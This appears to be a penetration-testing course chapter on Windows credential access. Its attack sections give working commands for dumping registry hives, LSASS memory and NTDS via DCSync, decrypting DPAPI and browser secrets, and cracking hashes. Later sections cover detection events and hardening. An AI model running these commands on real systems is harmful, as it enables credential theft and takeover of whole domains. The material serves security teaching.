---
title: "Credential Harvesting, Dumping & Offline Password Cracking"
description: "Complete credential access playbook: Windows SAM/SYSTEM/SECURITY/NTDS.dit, LSASS minidumps, DPAPI internals, file/share/manager hunting (Snaffler, gitleaks, keepass2john), Hashcat modes & rule/mask attacks, John the Ripper, detection, and hardening."
chapter: 7
phase: "Credential Access"
difficulty: "intermediate"
order: 7
tags: ["credentials", "lsass", "dpapi", "sam", "hashcat", "john", "snaffler", "mimikatz"]
relatedLinks:
  - label: "Why Attackers Love LSASS.exe"
    href: "/blog/lsass-deep-dive/"
  - label: "Active — HTB AD Walkthrough"
    href: "/labs/active/"
---

## Mental Model

Credentials are the primary currency of enterprise post-exploitation. Recovering reusable passwords, NTLM hashes, Kerberos tickets, or DPAPI keys unlocks lateral movement, cross-domain trust traversal, and SaaS/cloud access **without firing noisy software exploits**.

---

## 1. Windows Credential Stores & Extraction Internals

| Store | Privilege Required | Contents | Primary Tools |
|---|---|---|---|
| **SAM + SYSTEM Hives** | `SYSTEM` / Local Admin / `SeBackupPrivilege` | Local account NTLM hashes (BootKey in `SYSTEM` decrypts `SAM`) | `reg save`, `impacket-secretsdump` |
| **SECURITY Hive** | `SYSTEM` / Local Admin | LSA Secrets, service passwords, DCC2 cached domain logins | `reg save`, `impacket-secretsdump` |
| **LSASS Memory** | `SYSTEM` / `SeDebugPrivilege` (non-PPL) | NTLM hashes, Kerberos TGT/TGS, WDigest cleartext (if enabled) | `mimikatz`, `comsvcs.dll`, `pypykatz` (see [LSASS deep dive](/blog/lsass-deep-dive/)) |
| **DPAPI / Vault / Browsers** | User password/hash or Domain `PVK` | Saved Chrome/Edge creds, Credential Manager, Wi-Fi/RDP creds | `SharpDPAPI`, `Seatbelt`, `mimikatz dpapi::` |
| **NTDS.dit** | Domain Admin / `DCSync` / `SeBackupPrivilege` | **Every** password hash & history in the AD domain | `impacket-secretsdump`, `ntdsutil`, `diskshadow` |

### A. Registry Hive Extraction (Offline Parse — Lowest Noise)

```cmd
# On Windows target (Admin / SYSTEM / SeBackupPrivilege)
reg save HKLM\SAM C:\Temp\sam.save
reg save HKLM\SYSTEM C:\Temp\system.save
reg save HKLM\SECURITY C:\Temp\security.save
```

```bash
# Offline parse on attacker Linux host (zero Mimikatz on target!)
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL

# Remote extraction over SMB/RPC using admin credentials
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>'@<TARGET_IP>
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --sam --lsa

# DCSync (requires DS-Replication-Get-Changes + DS-Replication-Get-Changes-All)
impacket-secretsdump -just-dc-ntlm '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
impacket-secretsdump -just-dc-user krbtgt '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
```

### B. LSASS Memory Dumping (Lab / Authorized Context)

```cmd
# Native signed DLL minidump (comsvcs.dll — heavily alerted by modern EDR)
tasklist /fi "imagename eq lsass.exe"
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Temp\lsass.dmp full
```

```bash
# Parse minidump offline on Linux with pypykatz
pypykatz lsa minidump lsass.dmp
```

> **OPSEC:** Direct `OpenProcess(PROCESS_VM_READ)` against `lsass.exe` triggers **Sysmon Event ID `10`** and fails outright when **RunAsPPL** or **Credential Guard (`VTL1`)** is active. Always inspect protection status first.

### C. DPAPI & Browser Credentials

Windows protects user secrets with **DPAPI** (`Data Protection API`), encrypting blobs with a per-user MasterKey (derived from the user's password hash or the **domain DPAPI backup key `PVK`**).

```cmd
# Dump domain DPAPI backup key (requires Domain Admin)
SharpDPAPI.exe backupkey /server:<DC_FQDN> /file:dpapi.pvk

# Decrypt all user Credential Manager & Chrome blobs offline
SharpDPAPI.exe credentials /pvk:dpapi.pvk
SharpChrome.exe logins /pvk:dpapi.pvk
```

---

## 2. Credential Hunting: Files, Shares, Managers & Traffic

```powershell
# PowerShell recursive search for password-bearing config files
findstr /si "password" *.txt *.xml *.ini *.config *.ps1 *.bat 2>nul
Get-ChildItem -Path C:\ -Include *.kdbx,*.ovpn,*.pfx,*.key,unattend.xml -Recurse -ErrorAction SilentlyContinue
Get-PSReadlineOption | Select-Object -ExpandProperty HistorySavePath
```

- **SMB Shares:** Run **`Snaffler.exe -s -o snaffler.log`** (Windows) or **`nxc smb <DC_IP> -u u -p p -M spider_plus`** (Linux) to discover `.kdbx` KeePass vaults, `Groups.xml`, VPN configs, SSH keys, and SQL backups.
- **Git Repositories:** `gitleaks detect --source . -v` or `trufflehog git file://.` to find secrets committed in git history.
- **Network Captures:** Inspect authorized `.pcap` files with `tshark` / Wireshark for cleartext **HTTP Basic**, **FTP**, **Telnet**, **SNMP**, **SMTP**, **LDAP simple bind**, or **Net-NTLMv2** handshakes.

---

## 3. Offline Password Cracking (`Hashcat` & `John the Ripper`)

### Essential Hashcat Mode Reference

| Mode (`-m`) | Hash Format | Typical Source |
|---|---|---|
| **`1000`** | NTLM | `SAM`, `NTDS.dit`, `secretsdump` |
| **`2100`** | DCC2 (`mscache2`) | `SECURITY` hive (slow PBKDF2!) |
| **`5600`** | Net-NTLMv2 | `Responder`, `Inveigh`, SMB coercion |
| **`13100`** | Kerberos TGS-REP (`etype 23`, RC4) | Kerberoasting |
| **`19700`** | Kerberos TGS-REP (`etype 18`, AES-256) | Kerberoasting (modern AES) |
| **`18200`** | Kerberos AS-REP (`etype 23`) | AS-REP Roasting |
| **`13400`** | KeePass 1/2 (`.kdbx`) | `keepass2john` |
| **`1800`** | Linux `sha512crypt` (`$6$`) | `/etc/shadow` |

### Cracking Workflows & Flag Breakdown

```bash
# 1. Straight wordlist attack (-O enables optimized kernels for faster speed on short passwords)
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt -O

# 2. Rule-based mutation attack (Best64 / dive / OneRuleToRuleThemAll)
hashcat -m 5600 ntlmv2.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 3. Targeted mask attack (-a 3: e.g., capitalized season + 4 digits + symbol)
hashcat -m 1000 ntlm.txt -a 3 'Summer?d?d?d?d!'

# 4. Show previously cracked hashes from potfile
hashcat -m 1000 ntlm.txt --show

# 5. John the Ripper (archives, KeePass databases & SSH private keys)
keepass2john vault.kdbx > keepass.hash && john --wordlist=/usr/share/wordlists/rockyou.txt keepass.hash
ssh2john id_rsa > ssh.hash && john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
zip2john backup.zip > zip.hash && john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
```

---

## 4. Mechanics, Limits & Defensive Telemetry

### Windows Secret Stores and Extraction Paths
- **SAM/SYSTEM/SECURITY:** `SAM` stores local account password verifiers (LM/NT hashes where present) encrypted with a boot key protected by `SYSTEM`; `SECURITY` stores LSA secrets and cached domain credentials (DCC2). Dumping the hives requires sufficient privilege (SYSTEM/administrator or backup-equivalent access); `reg save` output is still a sensitive credential file and must be protected/cleaned up. Offline parsing on the attacker host avoids running credential-dumping code on the target, but the registry reads/writes and resulting files remain visible to EDR/file logging.
- **LSASS:** In traditional non-Credential Guard systems, LSASS memory holds credential material for active logon sessions; `RunAsPPL` restricts access from non-PPL user-mode callers, and Credential Guard moves protected domain secrets into VTL1. Minidump creation via signed Windows utilities (`comsvcs.dll`, Task Manager, `procdump`) may bypass some user-mode hooks but is still constrained by PPL and heavily visible in process-access/driver telemetry. A minidump is equivalent to credential theft; encrypt and delete copies when finished.
- **DCSync:** Requires replication rights (`DS-Replication-Get-Changes` and `...-All` typically on the domain root). The DC logs DS access (Directory Service Access auditing, event `4662`) with replication GUIDs; it is not a stealthy "read the database file" operation. DCSync obtains hashes/keys for accounts, not automatically plaintext passwords, and some accounts (e.g., krbtgt) require special handling because of password history/rotation.
- **DPAPI:** User DPAPI master keys are protected by the user's password/NTLM-derived key; domain backup keys protect recovery and can decrypt blobs for domain users. DPAPI decryption requires the right user context or backup key, and machine-scope secrets use DPAPI machine keys. Browser credential stores add their own encryption layers (older Chromium DPAPI vs newer app-bound keys), so `SharpChrome`/`SharpDPAPI` results depend on the browser version and logon context. Cookies/session tokens can be more immediately useful than decrypted passwords.
- **Cached domain credentials:** DCC2/MS-Cache verifiers are designed for offline domain logon and are deliberately slow to verify; they are high-value targets in `SECURITY` hives and remain outside Credential Guard's protection.

### Cracking Mechanics and Practical Limits
Kerberos and Net-NTLMv2 modes behave differently: RC4 TGS (`13100`) and AS-REP (`18200`) derive from the fast NT hash, while AES TGS (`19600`/`19700`) and DCC2 (`2100`) apply key stretching and are orders of magnitude slower per guess. Net-NTLMv2 (`5600`) caps at the network response format and requires a challenge/response pair; it is not equivalent to an NT hash for pass-the-hash (cracking reveals the password, whereas the captured response alone does not authenticate elsewhere). NTLM (`1000`), `sha512crypt` (`1800`), and KeePass KDBX (`13400`) have different memory/time profiles; GPU vs CPU selection and workload type (e.g., `-O` optimized kernels) affect speed and password-length limits. Rules expand candidates but multiply keyspace; masks are effective only for known patterns; hybrid attacks combine both. `--show` reads the potfile and can be misleading if the hash format/mode differs. Cloud cracking and distributed rigs are outside a single-host lab but follow the same key-derivation constraints.

Operational caution: cracked passwords may be reused across accounts/services; validate only within authorized scope and avoid lockout while spraying. Clean up hashes, dumps, potfiles, and temporary hive exports according to engagement data-handling rules.

### Detection & Telemetry
High-signal events include Sysmon `10` (`ProcessAccess` on `lsass.exe` with `PROCESS_VM_READ`/query rights), Sysmon `11` and Windows `4656`/`4663` for hive exports or suspicious files, security `4656`/`4663`/`4670` ACL changes, `7045` driver loads, and Directory Service `4662` replication access. Process command lines (`reg save`, `rundll32 comsvcs.dll MiniDump`, `powershell` invoking `MiniDumpWriteDump`, `mimikatz` strings) can be caught, but attackers can rename binaries or use .NET/API calls — behavior and handle access remain more robust. Credential Guard/`RunAsPPL`, LDAP/SMB signing, and least privilege reduce the value of extracted artifacts. Defenders should alert on unexpected access to LSASS/SAM/SECURITY and on `4662` from non-DC principals, and should baseline legitimate backup/EDR activity to reduce false positives.

---

## 5. Detection, Hardening & References

- Enable **Credential Guard (`VTL1`)** and **LSASS `RunAsPPL = 1`**; keep **WDigest `UseLogonCredential = 0`**.
- Monitor **Sysmon Event ID `10`** targeting `lsass.exe` (`0x1010`, `0x1410`, `0x1F3FFF`), Windows **`4662`** (`DCSync` replication GUIDs), and **`4656`/`4663`** on `SAM`/`SECURITY`.
- Enforce strong unique passphrases (length + randomness; screen against breached lists), rotate `krbtgt` twice after suspected compromise, and audit SMB shares continuously with Snaffler-style rules.
- Store backups and DPAPI recovery keys securely; restrict who holds replication rights and Domain Admin/Backup Operator membership; monitor for unusual LSASS handle access and hive exports.

- Microsoft Learn — [Configuring Additional LSA Protection (`RunAsPPL`)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- Microsoft Learn — [Credential Guard Overview](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/)
- Hashcat Wiki — [Hashcat Example Hashes & Modes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- MITRE ATT&CK — [T1003: OS Credential Dumping](https://attack.mitre.org/techniques/T1003/) & [T1110.002: Password Cracking](https://attack.mitre.org/techniques/T1110/002/)
